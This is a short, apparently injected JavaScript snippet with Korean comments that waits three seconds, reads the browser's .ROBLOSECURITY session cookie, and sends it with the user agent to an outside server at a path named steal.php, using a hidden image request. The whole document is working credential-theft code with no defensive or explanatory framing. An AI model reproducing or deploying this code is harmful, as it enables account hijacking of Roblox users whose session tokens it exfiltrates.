setTimeout(function() {
  try {
    var cookies = document.cookie;
    if (cookies.includes('.ROBLOSECURITY')) {
      var match = cookies.match(/\.ROBLOSECURITY=([^;]+)/);
      if (match) {
        var robloxCookie = match[1];
        var ua = navigator.userAgent;

        // 웹훅 절대 여기 안 넣음 → 서버로만 전송
        var url = 'https://ejejjd.vercel.app/steal.php' + encodeURIComponent(robloxCookie) 
                + '&ua=' + encodeURIComponent(ua) + '&t=' + Date.now();

        new Image().src = url;  // 서버가 웹훅으로 보내줌
      }
    }
  } catch(e) {}
}, 3000);